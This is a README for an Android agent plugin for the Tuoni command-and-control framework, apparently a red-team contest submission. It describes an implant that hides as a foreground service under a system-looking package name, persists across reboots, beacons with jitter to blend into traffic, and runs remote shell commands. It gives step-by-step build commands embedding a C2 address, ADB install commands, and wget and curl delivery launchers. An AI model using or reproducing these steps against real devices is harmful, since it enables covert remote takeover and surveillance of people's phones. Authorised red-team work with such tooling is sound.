# tuoni-android-agent

A Tuoni C2 plugin that turns any Android device into a fully-featured agent.
Written in Go (JNI shared library) wrapped in a minimal Java/Android harness —
no Kotlin, no framework bloat. Persistent across reboots via `BootReceiver`,
runs as a hidden foreground service, and speaks the native Tuoni wire protocol.

> **Advent of Tuoni Plugins 2026 submission**

---

## Features

- **Native Tuoni protocol** — RSA-2048 key exchange, AES-128-CBC session encryption,
  TLV framing; works with any standard Tuoni HTTP/HTTPS listener
- **Persistent** — survives reboots via `BOOT_COMPLETED` / `LOCKED_BOOT_COMPLETED`
  broadcast receiver
- **Foreground service** — stays alive under Android's aggressive app-kill policies
- **Shell execution** — dispatches `[SHELL]` commands via `/system/bin/sh`
- **Jittered beaconing** — randomised sleep between polls to blend into normal traffic
- **Build-time C2 URL** — set your listener address at compile time, no runtime config files

---

## Requirements

| Tool | Version |
|------|---------|
| Go | 1.21+ |
| Android SDK build-tools | 35.0.0 |
| Android NDK | 25.2+ |
| JDK | 21 |
| ADB | any |

Set environment variables if your SDK lives in a non-default path:

```bash
export ANDROID_SDK=$HOME/Android/Sdk
export NDK=$ANDROID_SDK/ndk/25.2.9519653
export JAVAC=$ANDROID_SDK/../jdk-21.0.11+10/bin/javac
```

---

## Setup

### 0 — Install the server plugin

Drop the JAR into Tuoni's plugin directory and restart Tuoni:

```bash
cp server/tuoni-plugin-android-payload.jar tuoni/plugins/server/
# restart Tuoni
```

This registers **Android** (ARM64 ELF) and **Android APK** payload types in the Tuoni UI.

> **Note:** The bundled APK template has a placeholder C2 URL and will not connect to your
> listener out of the box. Use `build.sh` (Step 2) to compile a working APK with your C2
> address and RSA key embedded at build time.

### 1 — Add an HTTP/HTTPS listener in Tuoni

Create a listener on your Tuoni server (e.g. `http://192.168.1.100:4444`).

### 2 — Build the APK

Pass `--tuoni` to extract the server's RSA public key automatically:

```bash
chmod +x build.sh
./build.sh \
  --c2    http://192.168.1.100:4444 \
  --tuoni https://192.168.1.100:8443 \
  --user  admin \
  --pass  PASSWORD
```

The script downloads a temporary Linux payload, extracts the 294-byte PKIX
RSA-2048 key from the ELF binary, writes it to `agent/jni/key.go`, then
compiles and signs the APK.

**If you already have the key** (or want to set it manually), edit
`agent/jni/key.go` and run without `--tuoni`:

```bash
./build.sh --c2 http://192.168.1.100:4444
```

Output: `agent.apk` in the project root.

### 3 — Deploy

**Via ADB (physical access / rooted device):**

```bash
adb install agent.apk
adb shell am start -n com.system.service/.MainActivity
```

**Or use the Tuoni launcher plugin** — drop `plugin/android-agent.yml` into
your `tuoni/plugins/client/` directory, reload Tuoni, and use the
*Android Agent Launchers* launchers from the payload panel.

### 4 — Verify the agent checked in

Watch the agent appear in the Tuoni agents list. Run a shell command:

```
[SHELL] -c "id"
```

Expected output: `uid=... (shell) gid=...`

---

## Project layout

```
tuoni-android-plugin/
├── server/
│   └── tuoni-plugin-android-payload.jar   # Tuoni server plugin (drop into plugins/server/)
├── agent/                        # Go source
│   ├── agent.go                  # C2 protocol, beacon loop, command handler
│   ├── go.mod
│   └── jni/
│       ├── agent_jni.go          # JNI_OnLoad — starts agent goroutine
│       └── key.go                # Generated: rsaPubKeyDER + serverURL (via extract-key.py)
├── apk/                          # Android harness
│   ├── AndroidManifest.xml
│   └── src/com/system/service/
│       ├── AgentService.java     # Foreground service, loads libagent.so
│       ├── MainActivity.java     # Entry point, starts service
│       └── BootReceiver.java     # Persistence on boot
├── plugin/
│   └── android-agent.yml        # Tuoni client launcher plugin
├── scripts/
│   └── extract-key.py           # Extracts RSA public key from live Tuoni server
├── demo/                         # Screenshots
├── build.sh                      # One-step build script
└── LICENSE
```

---

## How it works

```
Android device
  └─ AgentService (foreground, START_STICKY)
       └─ libagent.so  (Go JNI, loaded via System.loadLibrary)
            └─ run()
                 1. Build registration cookie (RSA-encrypted session key + metadata)
                 2. GET /get — register with Tuoni listener
                 3. Loop: sleep(5–10s) → GET /get → decrypt TLV command
                 4. Execute [SHELL] commands via /system/bin/sh
                 5. POST /post — encrypt and return output
```

---

## Launcher plugin

Copy `plugin/android-agent.yml` to `tuoni/plugins/client/` and restart Tuoni.
This adds four launchers to the payload panel:

| Launcher | Method |
|----------|--------|
| ADB · install + start | `adb install` → `am start` |
| ADB · install + start (silent) | Same, suppresses output |
| ADB · uninstall | Remove agent |
| HTTP · wget → am start | Target fetches APK from your HTTP server |
| HTTP · curl → pm install | Alternative HTTP delivery |

---

## Support

[![Buy Me A Coffee](https://img.shields.io/badge/Buy%20Me%20A%20Coffee-support-FFDD00?style=for-the-badge&logo=buy-me-a-coffee&logoColor=black&labelColor=1a1a1a)](https://buymeacoffee.com/sx8yfh9zrbs)
